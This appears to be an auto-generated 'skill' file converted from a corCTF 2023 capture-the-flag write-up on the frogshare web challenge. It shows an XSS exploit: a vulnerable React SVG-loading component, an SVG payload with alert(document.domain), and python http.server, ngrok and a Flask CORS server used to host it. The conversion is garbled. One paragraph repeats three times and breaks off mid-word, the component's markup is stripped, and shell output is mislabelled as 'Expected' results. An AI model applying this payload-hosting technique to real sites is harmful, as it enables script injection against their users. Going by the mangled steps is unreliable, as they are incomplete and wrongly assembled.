---
id: challenge-frogshare-1f8149
name: frogshare
description: Contributor: @flocto, @Elmou (abdelmoumen) Solved by: @siunam 33 solves / 193 points Author: jazzpizazz Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆
category: web
triggers: [frogshare, xss, corctf 2023]
tools: [burpsuite, python, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-ab78cf996e50
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# frogshare

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-ab78cf996e50.json` (`TECH-B135AC8F702A0192`)
**Source validation:** `imported`

## When to use

- frogshare
- xss
- corCTF 2023

## Steps

### 1. Enumeration

Home page: In the index page (/), we can register a new account or login. Let's register an account! After logged in, we can see some shared frogs by the admin, and able to share a frog in the bottom-right corner's button: Let's create a frog! After created a frog, we can update it's detail via bottom-right corner's button: Burp Suite HTTP history: When we submit the new frog's detail, it'll send a PATCH request to /api/frog?id=, with the frog's detail in JSON format. Also, we can send an URL to

```bash
import { useMemo, memo } from "react";
import "external-svg-loader";
import { Tooltip } from "react-tooltip";
import useIsMounted from "@/hooks/useIsMounted";

const Frog = memo(({ frog }) => {
    const { isMounted } = useIsMounted();

    const { name, img, creator } = frog;

    const svgProps = useMemo(() => {
        try {
            return JSON.parse(frog.svgProps);
        } catch {
            return null;
        }
    }, [frog.svgProps]);

    if (!isMounted) return null;
    return (
        <>
            
                
                    
                
                {name}
            
            
        
    );
});

Frog.displayName = "Frog";

export default Frog;
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/corCTF-2023/web/frogshare)-[2023.07.31|14:41:03(HKT)] └> file frogshare.tar.gz frogshare.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 419840 ┌[siunam♥Mercury]-(~/ctf/corCTF-2023/web/frogshare)-[2023.07.31|14:41:05(HKT)] └> tar xf frogshare.tar.gz ┌[siunam♥Mercury]-(~/ctf/corCTF-2023/web/frogshare)-[2023.07.31|14:41:09(HKT)] └> ls -lah frogshare total 244K drwxr-xr-x 8 siunam nam 4.0K Jul 26 04:00 . drwxr-xr-x 3 siunam nam 4.0K Jul 31 14:41 .. -rw-r-

### 2. Exploitation

According to PayloadsAllTheThings, we can use the following payloads: Let's use the first one: To host the SVG payload, we can use Python's http.server module and ngrok to do port forwarding: Then, update our frog's "SVG url": Go back to our shared frog: Wait... Our SVG URL is blocked by CORS (Cross-Origin Resource Sharing) due to SOP (Same Origin Policy)? According to external-svg-loader documentation, it said: Ahh, external-svg-loader uses XHR (XMLHttpRequest) to fetch files. To solve this iss Documented artifact: alert(document.domain);

**Expected:** ┌[siunam♥Mercury]-(~/ctf/corCTF-2023/web/frogshare)-[2023.07.31|15:23:04(HKT)] └> ngrok http 80 [...] Forwarding https://2eb1-[...].ngrok-free.app -> http://localhost:80 [...]

### 3. Exploitation (command 2)

According to PayloadsAllTheThings, we can use the following payloads: Let's use the first one: To host the SVG payload, we can use Python's http.server module and ngrok to do port forwarding: Then, update our frog's "SVG url": Go back to our shared frog: Wait... Our SVG URL is blocked by CORS (Cross-Origin Resource Sharing) due to SOP (Same Origin Policy)? According to external-svg-loader documentation, it said: Ahh, external-svg-loader uses XHR (XMLHttpRequest) to fetch files. To solve this iss

```bash
┌[siunam♥Mercury]-(~/ctf/corCTF-2023/web/frogshare)-[2023.07.31|15:22:41(HKT)]
└> cat payload.svg

  
  
    alert(document.domain);
  

┌[siunam♥Mercury]-(~/ctf/corCTF-2023/web/frogshare)-[2023.07.31|15:22:44(HKT)]
└> python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/corCTF-2023/web/frogshare)-[2023.07.31|15:23:04(HKT)] └> ngrok http 80 [...] Forwarding https://2eb1-[...].ngrok-free.app -> http://localhost:80 [...]

### 4. Exploitation (command 3)

According to PayloadsAllTheThings, we can use the following payloads: Let's use the first one: To host the SVG payload, we can use Python's http.server module and ngrok to do port forwarding: Then, update our frog's "SVG url": Go back to our shared frog: Wait... Our SVG URL is blocked by CORS (Cross-Origin Resource Sharing) due to SOP (Same Origin Policy)? According to external-svg-loader documentation, it said: Ahh, external-svg-loader uses XHR (XMLHttpRequest) to fetch files. To solve this iss

```python
#!/usr/bin/env python3
from flask import Flask, send_file
from flask_cors import CORS

app = Flask(__name__)

# Access-Control-Allow-Origin: *
CORS(app)

@app.route('/payload')
def serveSvgPayload():
    svgPayloadFile = 'payload.svg'
    return send_file(svgPayloadFile)

if __name__ == '__main__':
    app.run(port=80, debug=True)
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/corCTF-2023/web/frogshare)-[2023.07.31|15:23:04(HKT)] └> ngrok http 80 [...] Forwarding https://2eb1-[...].ngrok-free.app -> http://localhost:80 [...]

## Placeholders to review

`HKT`, `CORS`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
